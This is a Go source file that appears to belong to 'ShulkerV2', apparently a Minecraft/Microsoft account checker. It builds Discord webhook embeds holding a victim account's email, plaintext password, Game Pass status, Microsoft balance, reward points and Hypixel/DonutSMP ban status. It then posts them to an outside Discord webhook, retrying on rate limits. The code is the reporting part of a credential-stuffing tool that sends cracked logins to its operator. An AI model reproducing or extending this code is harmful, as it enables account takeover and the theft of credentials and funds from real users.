package main

import (
	"bytes"
	"encoding/json"
	"fmt"
	"net/http"
	"strings"
	"time"
)

type WebhookEmbed struct {
	Title       string         `json:"title,omitempty"`
	Description string         `json:"description,omitempty"`
	Color       int            `json:"color,omitempty"`
	Fields      []WebhookField `json:"fields,omitempty"`
	Footer      *WebhookFooter `json:"footer,omitempty"`
	Thumbnail   *WebhookImage  `json:"thumbnail,omitempty"`
	Timestamp   string         `json:"timestamp,omitempty"`
}

type WebhookField struct {
	Name   string `json:"name"`
	Value  string `json:"value"`
	Inline bool   `json:"inline,omitempty"`
}

type WebhookFooter struct {
	Text    string `json:"text"`
	IconURL string `json:"icon_url,omitempty"`
}

type WebhookImage struct {
	URL string `json:"url"`
}

type WebhookPayload struct {
	Username  string         `json:"username,omitempty"`
	AvatarURL string         `json:"avatar_url,omitempty"`
	Embeds    []WebhookEmbed `json:"embeds"`
}

func buildWebhookEmbed(title, description string, color int) WebhookEmbed {
	return WebhookEmbed{
		Title:       title,
		Description: description,
		Color:       color,
		Footer: &WebhookFooter{
			Text: Version + " • discord.gg/donutsmp",
		},
		Timestamp: time.Now().UTC().Format(time.RFC3339),
	}
}

func buildAccountWebhookEmbed(email, password, username, uuid,
	gamepass, msBalance, rewardPoints, hypixelInfo, donutInfo string) WebhookEmbed {

	var fields []WebhookField

	fields = append(fields, WebhookField{Name: "📧 Email", Value: fmt.Sprintf("||%s||", email), Inline: true})
	fields = append(fields, WebhookField{Name: "🔑 Password", Value: fmt.Sprintf("||%s||", password), Inline: true})
	fields = append(fields, WebhookField{Name: "👤 Username", Value: username, Inline: true})

	if uuid != "" {
		fields = append(fields, WebhookField{Name: "🆔 UUID", Value: uuid, Inline: false})
	}
	if gamepass != "" && gamepass != "No License" {
		fields = append(fields, WebhookField{Name: "🎮 Game Pass", Value: gamepass, Inline: true})
	}
	if msBalance != "" {
		fields = append(fields, WebhookField{Name: "💰 MS Balance", Value: msBalance, Inline: true})
	}
	if rewardPoints != "" {
		fields = append(fields, WebhookField{Name: "⭐ Reward Points", Value: rewardPoints + " pts", Inline: true})
	}
	if hypixelInfo != "" {
		icon := "🟡"
		if strings.Contains(hypixelInfo, "Banned") {
			icon = "🔴"
		} else if strings.Contains(hypixelInfo, "Clean") {
			icon = "🟢"
		}
		fields = append(fields, WebhookField{Name: icon + " Hypixel", Value: hypixelInfo, Inline: false})
	}
	if donutInfo != "" {
		icon := "🍩"
		if strings.Contains(donutInfo, "Banned") {
			icon = "🔴"
		} else if strings.Contains(donutInfo, "Clean") {
			icon = "🟢"
		}
		fields = append(fields, WebhookField{Name: icon + " DonutSMP", Value: donutInfo, Inline: false})
	}

	color := 0x5865F2
	if strings.Contains(gamepass, "Ultimate") {
		color = 0xFFD700
	} else if strings.Contains(gamepass, "GamePass") {
		color = 0x00FF7F
	}

	thumbURL := fmt.Sprintf("https://crafatar.com/avatars/%s?overlay", uuid)

	return WebhookEmbed{
		Title:  fmt.Sprintf("✅  %s", username),
		Color:  color,
		Fields: fields,
		Footer: &WebhookFooter{
			Text:    Version + " • discord.gg/donutsmp",
			IconURL: "https://cdn.discordapp.com/attachments/1331822684136538175/1452257709436043442/Xbox_Codes_fetched_by_ShulkerV2.png",
		},
		Thumbnail: &WebhookImage{URL: thumbURL},
		Timestamp: time.Now().UTC().Format(time.RFC3339),
	}
}

// sendWebhook posts an embed to a Discord webhook URL with retry on rate limit.
// Call inside a goroutine (go sendWebhook(...)) so it never blocks the checker.
func sendWebhook(webhookURL string, embed WebhookEmbed) {
	if webhookURL == "" {
		return
	}

	payload := WebhookPayload{
		Username:  "ShulkerV2",
		AvatarURL: "https://cdn.discordapp.com/attachments/1331822684136538175/1452257709436043442/Xbox_Codes_fetched_by_ShulkerV2.png",
		Embeds:    []WebhookEmbed{embed},
	}

	data, err := json.Marshal(payload)
	if err != nil {
		return
	}

	client := &http.Client{Timeout: 12 * time.Second}

	for attempt := 0; attempt < 3; attempt++ {
		req, err := http.NewRequest("POST", webhookURL, bytes.NewReader(data))
		if err != nil {
			return
		}
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("User-Agent", UserAgent)

		resp, err := client.Do(req)
		if err != nil {
			return
		}
		resp.Body.Close()

		switch {
		case resp.StatusCode == 204 || (resp.StatusCode >= 200 && resp.StatusCode < 300):
			return // success
		case resp.StatusCode == 429:
			time.Sleep(time.Duration(2+attempt) * time.Second)
			continue // retry
		default:
			return // non-retryable error
		}
	}
}
